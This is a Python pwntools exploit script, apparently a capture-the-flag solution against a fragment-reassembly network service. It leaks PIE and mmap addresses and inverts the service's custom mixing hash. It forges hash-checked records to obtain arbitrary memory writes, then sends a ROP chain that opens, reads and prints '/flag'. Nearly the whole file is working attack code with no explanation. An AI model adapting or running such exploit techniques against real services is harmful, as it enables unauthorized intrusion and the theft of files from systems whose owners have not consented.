from pwn import *
import re, struct, sys, time, random
import numpy as np
context.log_level='error'
MASK64=(1<<64)-1
HOST=sys.argv[1] if len(sys.argv)>1 else '127.0.0.1'
PORT=int(sys.argv[2]) if len(sys.argv)>2 else 9999
def MIX1(x):
    x&=MASK64; x^=x>>30; x=(x*0xbf58476d1ce4e5b9)&MASK64; x^=x>>27; x=(x*0x94d049bb133111eb)&MASK64; x^=x>>31; return x&MASK64
def inv_xor_shift(y,k):
    x=y; s=k
    while s<64: x^=y>>s; s+=k
    return x&MASK64
def INV_MIX1(y):
    x=inv_xor_shift(y,31); x=(x*pow(0x94d049bb133111eb,-1,1<<64))&MASK64; x=inv_xor_shift(x,27); x=(x*pow(0xbf58476d1ce4e5b9,-1,1<<64))&MASK64; return inv_xor_shift(x,30)
def rol(x,n): return ((x<<n)|(x>>(64-n)))&MASK64
C0=0x6a09e667f3bcc909; MAGIC=0x4d55584652414732; G=0x9e3779b185ebca87; D=0xd1b54a32d192ed03; P=0xa4093822299f31d0; C4=0x2545f4914f6cdd1d; SEED=0x243f6a8885a308d3
MUL_A=np.uint64(0xbf58476d1ce4e5b9); MUL_B=np.uint64(0x94d049bb133111eb)
INV_B=np.uint64(pow(0x94d049bb133111eb,-1,1<<64)); INV_A=np.uint64(pow(0xbf58476d1ce4e5b9,-1,1<<64))
def mix_np(x):
    x = x ^ (x >> np.uint64(30)); x = x * MUL_A; x = x ^ (x >> np.uint64(27)); x = x * MUL_B; x = x ^ (x >> np.uint64(31)); return x
def inv_np(y):
    x = y ^ (y >> np.uint64(31)) ^ (y >> np.uint64(62)); x = x * INV_B
    x = x ^ (x >> np.uint64(27)) ^ (x >> np.uint64(54)); x = x * INV_A
    x = x ^ (x >> np.uint64(30)) ^ (x >> np.uint64(60)); return x
ends=list(range(1,0x201))+list(range(0x10000,0x10201))+list(range(0x20000,0x20201))
offs=[]; lens=[]
for end in ends:
    for l in range(1, min(0x400,end)+1): offs.append(end-l); lens.append(l)
offs=np.array(offs,dtype=np.uint64); lens=np.array(lens,dtype=np.uint64)
base=np.array([(int(o)<<16)^int(l)^D for o,l in zip(offs,lens)],dtype=np.uint64)
ALL=(1<<64)-1; VARMASK=((1<<11)-1)|(((1<<18)-1)<<16); FIXMASK=(ALL^VARMASK)&ALL
Blist=[]
for end in range(0x20008,0x20201):
    lo=max(1,end-0x1ffe0)
    for l in range(lo,0x401):
        off=end-l
        if 0<=off<=0x21fff: Blist.append((off,l))
random.seed(999); random.shuffle(Blist)
class Client:
    def __init__(self): self.io=remote(HOST,PORT,ssl=True); self.io.recvuntil(b"> ")
    def op(self,n): self.io.sendline(str(n).encode())
    def wait_prompt(self): self.io.recvuntil(b"> ")
    def add(self,slot,off,length,data):
        self.op(2); self.io.recvuntil(b"id: "); self.io.sendline(str(slot).encode())
        self.io.recvuntil(b"offset: "); self.io.sendline(str(off).encode())
        self.io.recvuntil(b"length: "); self.io.sendline(str(length).encode())
        self.io.recvuntil(b"hex: "); self.io.sendline(data.hex().encode())
        r=self.io.recvline(); assert b"fragment queued" in r, r; self.wait_prompt()
    def assemble(self):
        self.op(3); line=self.io.recvline(); self.wait_prompt(); return line
    def inspect(self):
        self.op(4); line=self.io.recvline(); self.wait_prompt(); m=re.search(rb"route=([0-9a-f]+) receipt=([0-9a-f]+) epoch=(\d+)",line)
        return int(m.group(1),16),int(m.group(2),16),int(m.group(3))
    def probe(self,index):
        self.op(5); self.io.recvuntil(b"index: "); self.io.sendline(str(index).encode()); line=self.io.recvline(); self.wait_prompt()
        m=re.search(rb"probe\[(\d+)\]=([0-9a-f]+)",line); return int(m.group(2),16)
    def commit(self,word):
        self.op(6); self.io.recvuntil(b"word: "); self.io.sendline(hex(word).encode()); line=self.io.recvline(); self.wait_prompt(); return line

io=Client(); io.op(1); io.io.recvuntil(b"session opened"); io.wait_prompt()
route,receipt,E0=io.inspect(); a=inv_xor_shift(route,17); pie=a-0x1413; R=rol((a>>12)&MASK64,13)
y=receipt^C0^R; x=inv_xor_shift(y,17); mm=x<<12; K=C0^R^x
R2=K^C0; A=MIX1(R2^0x4e368cef761fc1da); Cg=MIX1((mm+0x18080)^K^0x3bd39e10cb0ef593); S=MIX1(R2^0xd16e48e277766e32)
print("pie",hex(pie),"mmap",hex(mm),flush=True)
E=0
for idx,t in enumerate([pie+0x9010, mm+0x18080, pie+0x9058]):
    e=E+1
    r=MIX1(((SEED*(E+1))&MASK64)^A); r=MIX1(r^((0xffe0<<16)&MASK64)^0x20^D); r=MIX1(r^((7<<56)&MASK64)^0x10^D); Anew=r
    stored=t^K
    h1=MIX1(((D*e)&MASK64)^Anew^stored^((G*1)&MASK64)^0x13198a2e03707344)
    h2=rol((((1<<32)&MASK64)^stored^e)^0x082efa98ec4e6c89,23)
    data=struct.pack("<QQIIQ",stored,h1,1,e,h2)
    h7=MIX1(Anew^K^((G*(E+1))&MASK64)^MAGIC)
    io.add(0,0xffe0,0x20,data); io.add(7,0,0x10,struct.pack("<QQ",MAGIC,h7))
    line=io.assemble(); assert b"reassembly complete" in line, line
    A=Anew; E=e; v=io.probe(0)
    S=MIX1(((((idx+1)*C4)&MASK64)^S)^rol(t,11)^v)
    print("probe",idx,hex(v),flush=True)
RET=v^K; print("RET",hex(RET),"epoch",E,"A",hex(A),flush=True)
H=rol(K,7)^Cg; invH=INV_MIX1(H); c7=((7<<56)&MASK64)^0x10^D

def solve_round(E,Aprev,ptr):
    r0=MIX1(((SEED*(E+1))&MASK64)^Aprev)
    F=mix_np(np.array([r0],dtype=np.uint64)^base)
    Fmask=F & np.uint64(FIXMASK)
    order=np.argsort(Fmask,kind='stable'); Fsort=Fmask[order]
    c3_arr=(base ^ np.uint64((2<<56)&MASK64)).astype(np.uint64)
    req1=np.uint64((D ^ (1<<56)) & FIXMASK)
    for (offB,lenB) in Blist:
        cB=((offB<<16)&MASK64)^((6<<56)&MASK64)^lenB^D
        for cnt in range(1,33):
            Areq=invH^K^((cnt*G)&MASK64)^Cg^S^ptr^(((E+1)*D)&MASK64)^P
            T=INV_MIX1(Areq)^c7; T3=INV_MIX1(T)^cB; invT3=INV_MIX1(T3)
            r2=np.uint64(invT3)^c3_arr; U=inv_np(r2)
            keys=(U^req1)&np.uint64(FIXMASK)
            pos=np.searchsorted(Fsort,keys); posc=np.clip(pos,0,len(Fsort)-1)
            m=(Fsort[posc]==keys)
            if m.any():
                for j in np.nonzero(m)[0]:
                    oi=int(order[posc[j]]); c2v=int(F[oi])^int(U[j])
                    z=c2v^D^(1<<56); off2=z>>16; len2=z&0xffff
                    if 1<=len2<=0x400 and off2<=0x21fff:
                        end2=off2+len2
                        if end2<=0x22000 and (end2&0xffff)<=0x200:
                            return cnt,offB,lenB,int(offs[oi]),int(lens[oi]),off2,len2,int(offs[j]),int(lens[j]),Areq
    return None

g_pop_rdi=pie+0x174b; g_pop_rsi=pie+0x1751; g_pop_rdx=pie+0x1753; g_ret=pie+0x12b8; g_mov_rdi_rax=pie+0x1757
plt_read=pie+0x11d0; plt_open=pie+0x1240; plt_write=pie+0x1170
stage1=[g_pop_rdi,0,g_pop_rsi,RET+64,g_pop_rdx,0x400,g_ret,plt_read]
for k,q in enumerate(stage1):
    ptr=RET+8*k
    sol=solve_round(E,A,ptr)
    assert sol is not None, f"no solution round {k}"
    cnt,offB,lenB,o0,l0,o1,l1,o2,l2,Areq=sol
    stored=ptr^K; e=E+1
    h3=rol(e^Cg^S^ptr^((cnt<<32)&MASK64),29)
    bdata=struct.pack("<QQIIQQ",stored,0,cnt,e,H,h3)
    payload=b"\x00"*(0x1ffe0-offB)+bdata; assert len(payload)<=lenB
    payload+=b"\x00"*(lenB-len(payload))
    h7=MIX1(Areq^K^((G*(E+1))&MASK64)^MAGIC)
    io.add(0,o0,l0,b"\x00"*l0); io.add(1,o1,l1,b"\x00"*l1); io.add(2,o2,l2,b"\x00"*l2)
    io.add(6,offB,lenB,payload); io.add(7,0,0x10,struct.pack("<QQ",MAGIC,h7))
    line=io.assemble(); assert b"reassembly complete" in line, line
    res=io.commit(q); assert b"word committed" in res, res
    A=Areq; E=e
    print("write",k,"ptr",hex(ptr),"cnt",cnt,"offB",hex(offB),"lenB",lenB,"A",hex(A),flush=True)

# place "/flag" in fragment array data area at pie+0x9088
io.add(0,0,8,b"/flag\x00\x00\x00")
buf=pie+0xa000
stage2=[g_pop_rdi,pie+0x9088,g_pop_rsi,0,g_pop_rdx,0,g_ret,plt_open,
        g_mov_rdi_rax,g_pop_rsi,buf,g_pop_rdx,0x100,plt_read,
        g_pop_rdi,1,g_pop_rsi,buf,g_pop_rdx,0x100,g_ret,plt_write,0]
payload2=b"".join(p64(x) for x in stage2)
print("triggering...",flush=True)
io.op(0); time.sleep(0.2); io.io.send(payload2)
out=b""
io.io.settimeout(3)
try:
    while True:
        d=io.io.recv(4096)
        if not d: break
        out+=d
        if len(out)>0x4000: break
except Exception as e:
    pass
print("OUTPUT:",out,flush=True)
